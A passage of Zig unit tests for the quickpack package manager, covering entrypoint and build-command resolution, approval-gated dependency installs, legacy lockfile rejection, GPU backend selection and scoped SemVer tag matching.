    try tmp.dir.writeFile(io, .{ .sub_path = "dep/quickpack.yaml", .data = pkg_yaml });
    const dep_dir = try std.fmt.allocPrint(alloc, ".zig-cache/tmp/{s}/dep", .{&tmp.sub_path});
    defer alloc.free(dep_dir);

    var pkg_m = try manifest.Manifest.parseFromYaml(alloc, pkg_yaml);
    defer pkg_m.deinit();

    // Case 1: consumer overrides `metal` without `.build`, sets `dep.build_cmd`.
    // Must use `dep.build_cmd`, NOT fall through to shadowed `pkg.metal.build`.
    {
        var consumer_m = try manifest.Manifest.parseFromYaml(alloc,
            \\backends:
            \\  ep786_pkg:
            \\    source: path
            \\    path: ./dep
            \\    build: zig build consumer-metal-fallback
            \\    entrypoints:
            \\      metal:
            \\        library: zig-out/lib/libconsumer_metal.dylib
            \\        symbol: qs_consumer_metal
            \\
        );
        defer consumer_m.deinit();
        const dep = consumer_m.findDepConst("ep786_pkg").?;

        var loaded = (try dep_manifest.loadDepEntrypointAt(alloc, io, dep, dep_dir, "metal", "macos", .source)).?;
        defer loaded.deinit(alloc);
        try std.testing.expectEqualStrings("zig-out/lib/libconsumer_metal.dylib", loaded.library);
        try std.testing.expectEqualStrings(
            "zig build consumer-metal-fallback",
            manifest.resolveBuildCommand(.{ .mode = .install, .dep = dep, .pkg = &pkg_m, .endpoint = "metal", .target_os = "macos" }).?.shell,
        );
    }

    // Case 2: consumer overrides `metal` without `.build` and without `dep.build_cmd`.
    // Must NOT fall through to shadowed `pkg.metal.build`.
    {
        var consumer_m = try manifest.Manifest.parseFromYaml(alloc,
            \\backends:
            \\  ep786_pkg:
            \\    source: path
            \\    path: ./dep
            \\    entrypoints:
            \\      metal:
            \\        library: zig-out/lib/libprebuilt_metal.dylib
            \\        symbol: qs_prebuilt_metal
            \\
        );
        defer consumer_m.deinit();
        const dep = consumer_m.findDepConst("ep786_pkg").?;

        try std.testing.expect(manifest.resolveBuildCommand(.{ .mode = .install, .dep = dep, .pkg = &pkg_m, .endpoint = "metal", .target_os = "macos" }) == null);
    }

    // Case 3: consumer `default.build` + `dep.build_cmd` on `cpu` (no specific match).
    // Selected entrypoint is consumer `default`, so its `.build` must match `loadDepEntrypointAt`.
    {
        var consumer_m = try manifest.Manifest.parseFromYaml(alloc,
            \\backends:
            \\  ep786_pkg:
            \\    source: path
            \\    path: ./dep
            \\    build: zig build dep-fallback
            \\    entrypoints:
            \\      default:
            \\        library: zig-out/lib/libconsumer_default.dylib
            \\        symbol: qs_consumer_default
            \\        build: zig build consumer-default
            \\
        );
        defer consumer_m.deinit();
        const dep = consumer_m.findDepConst("ep786_pkg").?;

        var loaded = (try dep_manifest.loadDepEntrypointAt(alloc, io, dep, dep_dir, "cpu", "macos", .source)).?;
        defer loaded.deinit(alloc);
        try std.testing.expectEqualStrings("zig-out/lib/libconsumer_default.dylib", loaded.library);
        try std.testing.expectEqualStrings("zig build consumer-default", loaded.build.?.legacyShell().?);
        try std.testing.expectEqualStrings(
            "zig build consumer-default",
            manifest.resolveBuildCommand(.{ .mode = .install, .dep = dep, .pkg = &pkg_m, .endpoint = "cpu", .target_os = "macos" }).?.shell,
        );
    }

    // Case 4: consumer overrides `default` without `.build` and without `dep.build_cmd` on `cpu`.
    // Must NOT fall through to shadowed `pkg.default.build`.
    {
        var consumer_m = try manifest.Manifest.parseFromYaml(alloc,
            \\backends:
            \\  ep786_pkg:
            \\    source: path
            \\    path: ./dep
            \\    entrypoints:
            \\      default:
            \\        library: zig-out/lib/libconsumer_default.dylib
            \\        symbol: qs_consumer_default
            \\
        );
        defer consumer_m.deinit();
        const dep = consumer_m.findDepConst("ep786_pkg").?;

        try std.testing.expect(manifest.resolveBuildCommand(.{ .mode = .install, .dep = dep, .pkg = &pkg_m, .endpoint = "cpu", .target_os = "macos" }) == null);
    }
}

test "quickpack.entrypoints (#786): install scan, build command, and qpk run agree when package endpoint beats consumer default" {
    const builtin = @import("builtin");
    const approval = @import("approval.zig");
    const runner = @import("runner.zig");
    const alloc = std.testing.allocator;
    const io = std.testing.io;
    const suffix = if (builtin.os.tag == .macos) ".dylib" else ".so";
    const host_os = if (builtin.os.tag == .macos) "macos" else "linux";
    const fake_shlib_printf = if (builtin.os.tag == .macos)
        "printf '\\317\\372\\355\\376\\014\\000\\000\\001\\000\\000\\000\\000\\006\\000\\000\\000'"
    else
        "printf '\\177ELF\\002\\001\\001\\000\\000\\000\\000\\000\\000\\000\\000\\000\\003\\000' && dd if=/dev/zero bs=46 count=1 2>/dev/null";

    var tmp = std.testing.tmpDir(.{});
    defer tmp.cleanup();
    const root_rel = try std.fmt.allocPrint(alloc, ".zig-cache/tmp/{s}", .{&tmp.sub_path});
    defer alloc.free(root_rel);

    const orig_cwd = try std.process.currentPathAlloc(io, alloc);
    defer alloc.free(orig_cwd);
    const orig_cwd_z = try alloc.dupeSentinel(u8, orig_cwd, 0);
    defer alloc.free(orig_cwd_z);

    const project_dir = try std.fmt.allocPrint(alloc, "{s}/{s}", .{ orig_cwd, root_rel });
    defer alloc.free(project_dir);
    const project_dir_z = try alloc.dupeSentinel(u8, project_dir, 0);
    defer alloc.free(project_dir_z);

    const pkg_yaml = try std.fmt.allocPrint(alloc,
        \\package:
        \\  name: ep786_be
        \\  version: 0.1.0
        \\  license: MIT
        \\entrypoints:
        \\  metal:
        \\    library: zig-out/lib/libquickmetal{s}
        \\    symbol: ep786_b_init
        \\    build: mkdir -p zig-out/lib && ({s}) > zig-out/lib/libquickmetal{s}
        \\
    , .{ suffix, fake_shlib_printf, suffix });
    defer alloc.free(pkg_yaml);

    const consumer_yaml = try std.fmt.allocPrint(alloc,
        \\package:
        \\  name: ep786-consumer
        \\  version: 0.1.0
        \\scripts:
        \\  dump: 'env | sort > dump.env'
        \\backends:
        \\  ep786_be:
        \\    source: path
        \\    path: ./dep_src
        \\    entrypoints:
        \\      default:
        \\        library: zig-out/lib/libquickcuda{s}
        \\        symbol: ep786_a_init
        \\
    , .{suffix});
    defer alloc.free(consumer_yaml);

    try tmp.dir.createDirPath(io, "dep_src");
    try tmp.dir.createDirPath(io, "qpk_home");
    try tmp.dir.writeFile(io, .{ .sub_path = "dep_src/quickpack.yaml", .data = pkg_yaml });
    try tmp.dir.writeFile(io, .{
        .sub_path = "dep_src/LICENSE",
        .data = "MIT License\nPermission is hereby granted, free of charge, without restriction.\n",
    });
    try tmp.dir.writeFile(io, .{ .sub_path = "quickpack.yaml", .data = consumer_yaml });

    try std.testing.expectEqual(@as(c_int, 0), std.c.chdir(project_dir_z.ptr));
    defer _ = std.c.chdir(orig_cwd_z.ptr);

    const qpk_home = try std.fmt.allocPrint(alloc, "{s}/qpk_home", .{project_dir});
    defer alloc.free(qpk_home);

    var consumer_m = try manifest.Manifest.parseFromYaml(alloc, consumer_yaml);
    defer consumer_m.deinit();
    const dep = consumer_m.findDepConst("ep786_be").?;

    // 1. Request and grant approval for the build selected on endpoint `metal`.
    var req: approval.Request = .{ .name = "ep786_be" };
    var pre_le = try fetcher.installDepWithOptions(alloc, io, dep, "metal", .{
        .target_triple = manifest.TargetTriple{ .backend = "metal", .os = host_os, .arch = "arm64" },
        .run_builds = false,
        .request = &req,
        .enforce_approval = true,
        .home_env = .{ .quickpack_home = qpk_home },
    });
    defer pre_le.deinit(alloc);
    try std.testing.expect(req.digest != null);
    try approval.check(alloc, io, .{ .quickpack_home = qpk_home }, req.digest.?, true);

    // 2. Run approved install: build produces `libquickmetal.<ext>`, and install scan must expect `libquickmetal.<ext>`
    //    (package `metal`), NOT `libquickcuda.<ext>` (consumer `default`).
    var le = try fetcher.installDepWithOptions(alloc, io, dep, "metal", .{
        .target_triple = manifest.TargetTriple{ .backend = "metal", .os = host_os, .arch = "arm64" },
        .run_builds = true,
        .enforce_approval = true,
        .home_env = .{ .quickpack_home = qpk_home },
    });
    defer le.deinit(alloc);

    // 3. `loadDepEntrypointAt` and `qpk run` must export the exact same `libquickmetal.<ext>` entrypoint.
    var loaded = (try dep_manifest.loadDepEntrypointAt(alloc, io, dep, ".quickpack/backends/ep786_be", "metal", host_os, .source)).?;
    defer loaded.deinit(alloc);
    const expected_rel = try std.fmt.allocPrint(alloc, "zig-out/lib/libquickmetal{s}", .{suffix});
    defer alloc.free(expected_rel);
    try std.testing.expectEqualStrings(expected_rel, loaded.library);
    try std.testing.expectEqualStrings("ep786_b_init", loaded.symbol.?);

    var env = std.process.Environ.Map.init(alloc);
    defer env.deinit();
    try env.put("HOME", qpk_home);
    const rc = try runner.runScriptWithOverrides(alloc, io, &env, .{ .home = .{ .quickpack_home = qpk_home } }, &consumer_m, "dump", &.{}, "metal", "apple-m4");
    try std.testing.expectEqual(@as(u8, 0), rc);

    const dump = try std.Io.Dir.cwd().readFileAlloc(io, "dump.env", alloc, .limited(256 * 1024));
    defer alloc.free(dump);
    const expected_lib_suffix = try std.fmt.allocPrint(alloc, "/.quickpack/backends/ep786_be/zig-out/lib/libquickmetal{s}\n", .{suffix});
    defer alloc.free(expected_lib_suffix);
    try std.testing.expect(std.mem.indexOf(u8, dump, "QPK_ENTRY_EP786_BE_LIB=") != null);
    try std.testing.expect(std.mem.indexOf(u8, dump, expected_lib_suffix) != null);
    try std.testing.expect(std.mem.indexOf(u8, dump, "QPK_ENTRY_EP786_BE_SYMBOL=ep786_b_init\n") != null);
}

test "quickpack.entrypoints (#786): consumer specific override with dep.build_cmd agrees across build, install scan, and qpk run" {
    const builtin = @import("builtin");
    const approval = @import("approval.zig");
    const runner = @import("runner.zig");
    const alloc = std.testing.allocator;
    const io = std.testing.io;
    const suffix = if (builtin.os.tag == .macos) ".dylib" else ".so";
    const host_os = if (builtin.os.tag == .macos) "macos" else "linux";
    const fake_shlib_printf = if (builtin.os.tag == .macos)
        "printf '\\317\\372\\355\\376\\014\\000\\000\\001\\000\\000\\000\\000\\006\\000\\000\\000'"
    else
        "printf '\\177ELF\\002\\001\\001\\000\\000\\000\\000\\000\\000\\000\\000\\000\\003\\000' && dd if=/dev/zero bs=46 count=1 2>/dev/null";

    var tmp = std.testing.tmpDir(.{});
    defer tmp.cleanup();
    const root_rel = try std.fmt.allocPrint(alloc, ".zig-cache/tmp/{s}", .{&tmp.sub_path});
    defer alloc.free(root_rel);

    const orig_cwd = try std.process.currentPathAlloc(io, alloc);
    defer alloc.free(orig_cwd);
    const orig_cwd_z = try alloc.dupeSentinel(u8, orig_cwd, 0);
    defer alloc.free(orig_cwd_z);

    const project_dir = try std.fmt.allocPrint(alloc, "{s}/{s}", .{ orig_cwd, root_rel });
    defer alloc.free(project_dir);
    const project_dir_z = try alloc.dupeSentinel(u8, project_dir, 0);
    defer alloc.free(project_dir_z);

    const pkg_yaml = try std.fmt.allocPrint(alloc,
        \\package:
        \\  name: ep786_ov
        \\  version: 0.1.0
        \\  license: MIT
        \\entrypoints:
        \\  metal:
        \\    library: zig-out/lib/libquickcuda{s}
        \\    symbol: ep786_pkg_metal
        \\    build: mkdir -p zig-out/lib && ({s}) > zig-out/lib/libquickcuda{s}
        \\
    , .{ suffix, fake_shlib_printf, suffix });
    defer alloc.free(pkg_yaml);

    const consumer_yaml = try std.fmt.allocPrint(alloc,
        \\package:
        \\  name: ep786-ov-consumer
        \\  version: 0.1.0
        \\scripts:
        \\  dump: 'env | sort > dump.env'
        \\backends:
        \\  ep786_ov:
        \\    source: path
        \\    path: ./dep_src
        \\    build: mkdir -p zig-out/lib && ({s}) > zig-out/lib/libquickmetal{s}
        \\    entrypoints:
        \\      metal:
        \\        library: zig-out/lib/libquickmetal{s}
        \\        symbol: ep786_consumer_metal
        \\
    , .{ fake_shlib_printf, suffix, suffix });
    defer alloc.free(consumer_yaml);

    try tmp.dir.createDirPath(io, "dep_src");
    try tmp.dir.createDirPath(io, "qpk_home");
    try tmp.dir.writeFile(io, .{ .sub_path = "dep_src/quickpack.yaml", .data = pkg_yaml });
    try tmp.dir.writeFile(io, .{
        .sub_path = "dep_src/LICENSE",
        .data = "MIT License\nPermission is hereby granted, free of charge, without restriction.\n",
    });
    try tmp.dir.writeFile(io, .{ .sub_path = "quickpack.yaml", .data = consumer_yaml });

    try std.testing.expectEqual(@as(c_int, 0), std.c.chdir(project_dir_z.ptr));
    defer _ = std.c.chdir(orig_cwd_z.ptr);

    const qpk_home = try std.fmt.allocPrint(alloc, "{s}/qpk_home", .{project_dir});
    defer alloc.free(qpk_home);

    var consumer_m = try manifest.Manifest.parseFromYaml(alloc, consumer_yaml);
    defer consumer_m.deinit();
    const dep = consumer_m.findDepConst("ep786_ov").?;

    var req: approval.Request = .{ .name = "ep786_ov" };
    var pre_le = try fetcher.installDepWithOptions(alloc, io, dep, "metal", .{
        .target_triple = manifest.TargetTriple{ .backend = "metal", .os = host_os, .arch = "arm64" },
        .run_builds = false,
        .request = &req,
        .enforce_approval = true,
        .home_env = .{ .quickpack_home = qpk_home },
    });
    defer pre_le.deinit(alloc);
    try std.testing.expect(req.digest != null);
    try approval.check(alloc, io, .{ .quickpack_home = qpk_home }, req.digest.?, true);

    // Approved install must execute `dep.build_cmd` (creating `libquickmetal.<ext>`), NOT package `metal.build`
    // (which would create `libquickcuda.<ext>` and trip the install scan expecting `libquickmetal.<ext>`).
    var le = try fetcher.installDepWithOptions(alloc, io, dep, "metal", .{
        .target_triple = manifest.TargetTriple{ .backend = "metal", .os = host_os, .arch = "arm64" },
        .run_builds = true,
        .enforce_approval = true,
        .home_env = .{ .quickpack_home = qpk_home },
    });
    defer le.deinit(alloc);

    var env = std.process.Environ.Map.init(alloc);
    defer env.deinit();
    try env.put("HOME", qpk_home);
    const rc = try runner.runScriptWithOverrides(alloc, io, &env, .{ .home = .{ .quickpack_home = qpk_home } }, &consumer_m, "dump", &.{}, "metal", "apple-m4");
    try std.testing.expectEqual(@as(u8, 0), rc);

    const dump = try std.Io.Dir.cwd().readFileAlloc(io, "dump.env", alloc, .limited(256 * 1024));
    defer alloc.free(dump);
    const expected_lib_suffix = try std.fmt.allocPrint(alloc, "/.quickpack/backends/ep786_ov/zig-out/lib/libquickmetal{s}\n", .{suffix});
    defer alloc.free(expected_lib_suffix);
    try std.testing.expect(std.mem.indexOf(u8, dump, expected_lib_suffix) != null);
    try std.testing.expect(std.mem.indexOf(u8, dump, "QPK_ENTRY_EP786_OV_SYMBOL=ep786_consumer_metal\n") != null);
}

test "#741: qpk run fails closed with LegacyLockfile on empty v1/v2 quickpack.lock" {
    const alloc = std.testing.allocator;
    const io = std.testing.io;
    const runner = @import("runner.zig");
    const resolution = @import("resolution.zig");

    var tmp = std.testing.tmpDir(.{});
    defer tmp.cleanup();
    const root = try tmp.dir.realPathFileAlloc(io, ".", alloc);
    defer alloc.free(root);
    const root_z = try alloc.dupeSentinel(u8, root, 0);
    defer alloc.free(root_z);

    const prev_cwd = try std.process.currentPathAlloc(io, alloc);
    defer alloc.free(prev_cwd);
    const prev_cwd_z = try alloc.dupeSentinel(u8, prev_cwd, 0);
    defer alloc.free(prev_cwd_z);

    try std.testing.expectEqual(@as(c_int, 0), std.c.chdir(root_z.ptr));
    defer _ = std.c.chdir(prev_cwd_z.ptr);

    var m = try manifest.Manifest.parseFromYaml(alloc,
        \\package:
        \\  name: empty-legacy-lock-test
        \\  version: 0.1.0
        \\scripts:
        \\  touch_out: 'printf ran > ran.txt'
        \\
    );
    defer m.deinit();

    var base_env = std.process.Environ.Map.init(alloc);
    defer base_env.deinit();
    try base_env.put("HOME", root);
    const run_env: runner.RunEnv = .{ .home = .{ .home = root } };

    const target_context = @import("target_context.zig");
    var tc = try target_context.resolveTargetContext(alloc, io, .{}, &m, "cpu", null);
    defer tc.deinit(alloc);
    const triple = tc.triple();

    // 1. Empty legacy v1 lockfile -> fails closed with LegacyLockfile without running script.
    try std.Io.Dir.cwd().writeFile(io, .{
        .sub_path = manifest.LOCK_FILE,
        .data = "version: 1\npackages: {}\n",
    });
    try std.testing.expectError(
        error.LegacyLockfile,
        runner.runScriptWithDeclaration(alloc, io, &base_env, run_env, &m, "touch_out", &.{}, &tc),
    );
    try std.testing.expectError(error.FileNotFound, std.Io.Dir.cwd().statFile(io, "ran.txt", .{}));

    // 2. Empty legacy v2 lockfile with resolution: null -> fails closed with LegacyLockfile without running script.
    try std.Io.Dir.cwd().writeFile(io, .{
        .sub_path = manifest.LOCK_FILE,
        .data = "version: 2\nresolution: null\npackages: {}\n",
    });
    try std.testing.expectError(
        error.LegacyLockfile,
        runner.runScriptWithDeclaration(alloc, io, &base_env, run_env, &m, "touch_out", &.{}, &tc),
    );
    try std.testing.expectError(error.FileNotFound, std.Io.Dir.cwd().statFile(io, "ran.txt", .{}));

    // 3. Empty legacy v3 lockfile -> fails closed with LegacyLockfile without running script.
    try std.Io.Dir.cwd().writeFile(io, .{
        .sub_path = manifest.LOCK_FILE,
        .data = "version: 3\nresolution: null\npackages: {}\n",
    });
    try std.testing.expectError(
        error.LegacyLockfile,
        runner.runScriptWithDeclaration(alloc, io, &base_env, run_env, &m, "touch_out", &.{}, &tc),
    );
    try std.testing.expectError(error.FileNotFound, std.Io.Dir.cwd().statFile(io, "ran.txt", .{}));

    // 4. Green control: valid empty v4 lockfile section with matching resolution fingerprint runs cleanly.
    var empty_v4 = manifest.Lockfile.init(alloc);
    defer empty_v4.deinit();
    const inputs = try resolution.prepare(&m);
    const sec_key = try manifest.formatSectionKeyAlloc(
        alloc,
        triple.backend,
        triple.os,
        triple.arch,
    );
    defer alloc.free(sec_key);
    {
        var sec = try manifest.LockSection.initCopy(
            alloc,
            sec_key,
            triple.backend,
            triple.os,
            triple.arch,
        );
        errdefer sec.deinit(alloc);
        sec.resolution = try sec.fingerprint(alloc, &m, false, inputs);
        try empty_v4.upsertSection(sec);
    }
    const v4_yaml = try empty_v4.serialize(alloc);
    defer alloc.free(v4_yaml);
    try std.Io.Dir.cwd().writeFile(io, .{ .sub_path = manifest.LOCK_FILE, .data = v4_yaml });
    {
        const rc = try runner.runScriptWithDeclaration(alloc, io, &base_env, run_env, &m, "touch_out", &.{}, &tc);
        try std.testing.expectEqual(@as(u8, 0), rc);
        const out = try std.Io.Dir.cwd().readFileAlloc(io, "ran.txt", alloc, .limited(64));
        defer alloc.free(out);
        try std.testing.expectEqualStrings("ran", out);
    }

    // 4b. v4 lockfile also fails closed with LegacyLockfile on `qpk run` (#1272).
    std.Io.Dir.cwd().deleteFile(io, "ran.txt") catch {};
    try std.Io.Dir.cwd().writeFile(io, .{
        .sub_path = manifest.LOCK_FILE,
        .data = "version: 4\nsections: {}\n",
    });
    try std.testing.expectError(
        error.LegacyLockfile,
        runner.runScriptWithDeclaration(alloc, io, &base_env, run_env, &m, "touch_out", &.{}, &tc),
    );

    // 5. Green control: valid empty v5 lockfile with no sections runs cleanly.
    std.Io.Dir.cwd().deleteFile(io, "ran.txt") catch {};
    try std.Io.Dir.cwd().writeFile(io, .{
        .sub_path = manifest.LOCK_FILE,
        .data = "version: 5\nsections: {}\n",
    });
    {
        const rc = try runner.runScriptWithDeclaration(alloc, io, &base_env, run_env, &m, "touch_out", &.{}, &tc);
        try std.testing.expectEqual(@as(u8, 0), rc);
        const out = try std.Io.Dir.cwd().readFileAlloc(io, "ran.txt", alloc, .limited(64));
        defer alloc.free(out);
        try std.testing.expectEqualStrings("ran", out);
    }
}

test "#826 S1: manifestProvidedBackendsAlloc unions named entrypoints, top-level endpoints, and backends deps without widening" {
    const alloc = std.testing.allocator;
    const qd = @import("quickdevice");

    // 1. quickcuda-style manifest (`default:` + `cuda:`): `default:` contributes nothing,
    //    so provided is ONLY `{"cuda"}` (never widened to catalog/metal/cpu).
    {
        var m = try manifest.Manifest.parseFromYaml(alloc,
            \\package:
            \\  name: quickcuda
            \\  version: 0.1.0
            \\entrypoints:
            \\  default:
            \\    library: zig-out/lib/libquickcuda.so
            \\    symbol: qs_backend_plugin_init
            \\  cuda:
            \\    library: zig-out/lib/libquickcuda.so
            \\    symbol: qs_backend_plugin_init
            \\
        );
        defer m.deinit();
        const provided = try recipe.manifestProvidedBackendsAlloc(alloc, &m);
        defer alloc.free(provided);
        try std.testing.expectEqual(@as(usize, 1), provided.len);
        try std.testing.expectEqualStrings("cuda", provided[0]);

        // On a Mac host without --device: refused with `--device <profile.yaml>` hint.
        const mac_gpu = [_]qd.devmatch.ProbeDeviceView{.{
            .id = "apple-m4",
            .chip = "Apple M4",
            .endpoints = &.{"metal"},
        }};
        var choice: qd.BackendChoicePrompt = .{};
        defer choice.deinit(alloc);
        try std.testing.expectError(
            error.NoUsableBackend,
            qd.devmatch.resolveBackend(alloc, .{ .gpus = &mac_gpu }, null, null, .{ .provided = provided }, &choice),
        );
        const msg = try choice.formatRefusal(alloc);
        defer alloc.free(msg);
        try std.testing.expect(std.mem.indexOf(u8, msg, "--device <profile.yaml>") != null);

        // With a CUDA declared fixture: resolves `cuda`.
        var cuda_dp = try qd.parseCompleteProfile(alloc,
            \\schema_version: 1
            \\device_id: nvidia-rtx-3090
            \\vendor: nvidia
            \\endpoints: [cuda]
            \\
        , null);
        defer cuda_dp.deinit(alloc);
        const resolved = try qd.devmatch.resolveBackend(alloc, .{ .gpus = &mac_gpu }, null, &cuda_dp, .{ .provided = provided }, null);
        try std.testing.expectEqualStrings("cuda", resolved.backend);
        try std.testing.expectEqual(qd.SelectionRule.declared_file, resolved.rule);
    }

    // 2. groups/attn-style manifest (top-level `endpoints: [metal]`): ONLY `{"metal"}`.
    {
        var m = try manifest.Manifest.parseFromYaml(alloc,
            \\package:
            \\  name: quickgroup-attn
            \\  version: 0.1.0
            \\endpoints:
            \\  - metal
            \\
        );
        defer m.deinit();
        const provided = try recipe.manifestProvidedBackendsAlloc(alloc, &m);
        defer alloc.free(provided);
        try std.testing.expectEqual(@as(usize, 1), provided.len);
        try std.testing.expectEqualStrings("metal", provided[0]);
    }

    // 3. Manifest with `backends: { quickcuda: ... }` dep: ONLY `{"cuda"}`.
    {
        var m = try manifest.Manifest.parseFromYaml(alloc,
            \\package:
            \\  name: cuda-consumer
            \\  version: 0.1.0
            \\backends:
            \\  quickcuda:
            \\    source: path
            \\    path: ./quickcuda
            \\
        );
        defer m.deinit();
        const provided = try recipe.manifestProvidedBackendsAlloc(alloc, &m);
        defer alloc.free(provided);
        try std.testing.expectEqual(@as(usize, 1), provided.len);
        try std.testing.expectEqualStrings("cuda", provided[0]);
    }

    // 4. Root quickpack.yaml-style (`default:`, OS/arch keys, GPU entrypoints + backends deps, NO `cpu`):
    //    on a 0-GPU host without flags -> refused with `--device <profile.yaml>` hint.
    {
        var m = try manifest.Manifest.parseFromYaml(alloc,
            \\package:
            \\  name: quicksilver
            \\  version: 0.1.0
            \\entrypoints:
            \\  default:
            \\    library: zig-out/lib/libquicksilver.dylib
            \\    symbol: qs_ext_init_backend
            \\  macos-arm64:
            \\    library: zig-out/lib/libquicksilver.dylib
            \\    symbol: qs_ext_init_backend
            \\  metal:
            \\    library: zig-out/lib/libquicksilver.dylib
            \\    symbol: qs_ext_init_backend
            \\  linux-x86_64:
            \\    library: zig-out/lib/libquicksilver.so
            \\    symbol: qs_ext_init_backend
            \\  cuda:
            \\    library: zig-out/lib/libquicksilver.so
            \\    symbol: qs_ext_init_backend
            \\  rdna4:
            \\    library: zig-out/lib/libquicksilver.so
            \\    symbol: qs_ext_init_backend
            \\  hip:
            \\    library: zig-out/lib/libquicksilver.so
            \\    symbol: qs_ext_init_backend
            \\backends:
            \\  quickcuda:
            \\    source: path
            \\    path: ./quickcuda
            \\
        );
        defer m.deinit();
        const provided = try recipe.manifestProvidedBackendsAlloc(alloc, &m);
        defer alloc.free(provided);
        try std.testing.expectEqual(@as(usize, 4), provided.len);
        for (provided) |p| {
            try std.testing.expect(!std.mem.eql(u8, p, "cpu"));
        }
        var choice: qd.BackendChoicePrompt = .{};
        defer choice.deinit(alloc);
        try std.testing.expectError(
            error.NoUsableBackend,
            qd.devmatch.resolveBackend(alloc, .{ .gpus = &.{} }, null, null, .{ .provided = provided }, &choice),
        );
        const msg = try choice.formatRefusal(alloc);
        defer alloc.free(msg);
        try std.testing.expect(std.mem.indexOf(u8, msg, "--device <profile.yaml>") != null);
    }

    // 5. Agnostic `libs:`-only manifest (empty union): resolves `cpu` with `.cpu_fallback` on 0-GPU host.
    {
        var m = try manifest.Manifest.parseFromYaml(alloc,
            \\package:
            \\  name: pure-lib-app
            \\  version: 0.1.0
            \\libs:
            \\  helper:
            \\    source: path
            \\    path: ./helper
            \\
        );
        defer m.deinit();
        const provided = try recipe.manifestProvidedBackendsAlloc(alloc, &m);
        defer alloc.free(provided);
        const res = try qd.devmatch.resolveBackend(alloc, .{ .gpus = &.{} }, null, null, .{ .provided = provided }, null);
        try std.testing.expectEqualStrings("cpu", res.backend);
        try std.testing.expectEqual(qd.SelectionRule.cpu_fallback, res.rule);
        try std.testing.expectEqualStrings("no usable GPU backend; using cpu", recipe.CPU_FALLBACK_NOTICE);
    }
}

test "#390: subdir SemVer resolution accepts only package-scoped tags and ignores root tags" {
    const alloc = std.testing.allocator;
    const ls_mixed =
        "1111111111111111111111111111111111111111\trefs/tags/quickbatch@0.1.0\n" ++
        "2222222222222222222222222222222222222222\trefs/tags/v0.1.3\n";

    // Subdir dependency (`allow_unscoped = false`): scoped tag `quickbatch@0.1.0` wins over higher root tag `v0.1.3`.
    var sub_m = (try semver.selectSharedTagScoped(alloc, ls_mixed, &.{"^0.1.0"}, &.{"quickbatch"}, &.{}, false)).?;
    defer sub_m.deinit(alloc);
    try std.testing.expectEqualStrings("quickbatch@0.1.0", sub_m.tag);
    try std.testing.expectEqualStrings("0.1.0", sub_m.version);
    try std.testing.expectEqualStrings("1111111111111111111111111111111111111111", sub_m.commit_sha);

    // Subdir dependency with only an unscoped root tag returns null (never falls back to root tag).
    const ls_root_only = "2222222222222222222222222222222222222222\trefs/tags/v0.1.3\n";
    const sub_none = try semver.selectSharedTagScoped(alloc, ls_root_only, &.{"^0.1.0"}, &.{"quickbatch"}, &.{}, false);
    try std.testing.expect(sub_none == null);

    // Repo-root dependency (`allow_unscoped = true`) still matches unscoped root tag `v0.1.3`.
    var root_m = (try semver.selectSharedTagScoped(alloc, ls_root_only, &.{"^0.1.0"}, &.{"quickbatch"}, &.{}, true)).?;
    defer root_m.deinit(alloc);
    try std.testing.expectEqualStrings("v0.1.3", root_m.tag);
    try std.testing.expectEqualStrings("0.1.3", root_m.version);
}

test "#953: dep target: refused, triple-only Lock v4 sections, earlier-v4 policy, drift, permits, and F4/D2(a) guards" {
    const alloc = std.testing.allocator;
    const io = std.testing.io;
    const approval = @import("approval.zig");
    const resolution = @import("resolution.zig");
    const lock_reader = @import("lock_reader.zig");

    // 1. #953 §1 / §7.1: any dependency `target:` fails with DependencyTargetUnsupported (NOT InvalidManifest).
    try std.testing.expectError(error.DependencyTargetUnsupported, manifest.Manifest.parseFromYaml(alloc,
        \\package:
        \\  name: bad-dep-target
        \\  version: 0.1.0
        \\kernels:
        \\  turbonax:
        \\    source: path
        \\    path: ./tn
        \\    target:
        \\      gpu_family: apple10
        \\      required_features: [nax_int8]
        \\
    ));

    // 2. Manifest.providedBackendsAlloc collects deduplicated sorted canonical backends.
    {
        var mp = try manifest.Manifest.parseFromYaml(alloc,
            \\package:
            \\  name: prov-test
            \\  version: 0.1.0
            \\entrypoints:
            \\  cuda:
            \\    library: lib/c.so
            \\  default:
            \\    library: lib/d.so
            \\  cpu:
            \\    library: lib/cpu.so
            \\backends:
            \\  quickmetal:
            \\    source: path
            \\    path: ./qm
            \\    endpoints: [metal]
            \\
        );
        defer mp.deinit();
        const prov = try mp.providedBackendsAlloc(alloc);
        defer {
            for (prov) |s| alloc.free(s);
            alloc.free(prov);
        }
        try std.testing.expectEqual(@as(usize, 3), prov.len);
        try std.testing.expectEqualStrings("cpu", prov[0]);
        try std.testing.expectEqualStrings("cuda", prov[1]);
        try std.testing.expectEqualStrings("metal", prov[2]);
    }

    // 3. Multi-section Lock v4 with one section per (backend, os, arch) triple (no per-device fields).
    var tmp = std.testing.tmpDir(.{});
    defer tmp.cleanup();
    const root = try std.fmt.allocPrint(alloc, ".zig-cache/tmp/{s}", .{&tmp.sub_path});
    defer alloc.free(root);

    const cwd = std.Io.Dir.cwd();
    const pkgs_root = try std.fmt.allocPrint(alloc, "{s}/pkgs", .{root});
    defer alloc.free(pkgs_root);
    for ([_][]const u8{ "turbonax", "trans_metal", "common", "parent" }) |pkg_name| {
        const pdir = try std.fmt.allocPrint(alloc, "{s}/{s}", .{ pkgs_root, pkg_name });
        defer alloc.free(pdir);
        try cwd.createDirPath(io, pdir);
        const lic_p = try std.fmt.allocPrint(alloc, "{s}/LICENSE", .{pdir});
        defer alloc.free(lic_p);
        try cwd.writeFile(io, .{ .sub_path = lic_p, .data = "MIT License\nPermission is hereby granted, free of charge.\n" });
        const data_p = try std.fmt.allocPrint(alloc, "{s}/data.txt", .{pdir});
        defer alloc.free(data_p);
        try cwd.writeFile(io, .{ .sub_path = data_p, .data = pkg_name });
    }
    const parent_yaml =
        \\package:
        \\  name: parent
        \\  version: 1.0.0
        \\  license: MIT
        \\kernels:
        \\  trans_metal:
        \\    source: path
        \\    path: ../trans_metal
        \\    endpoints: [metal]
        \\
    ;
    const parent_m_path = try std.fmt.allocPrint(alloc, "{s}/parent/quickpack.yaml", .{pkgs_root});
    defer alloc.free(parent_m_path);
    try cwd.writeFile(io, .{ .sub_path = parent_m_path, .data = parent_yaml });

    const app_yaml = try std.fmt.allocPrint(alloc,
        \\package:
        \\  name: s2a-app
        \\  version: 0.1.0
        \\entrypoints:
        \\  metal:
        \\    library: lib/m.dylib
        \\  cuda:
        \\    library: lib/c.so
        \\libs:
        \\  common:
        \\    source: path
        \\    path: {s}/common
        \\  parent:
        \\    source: path
        \\    path: {s}/parent
        \\kernels:
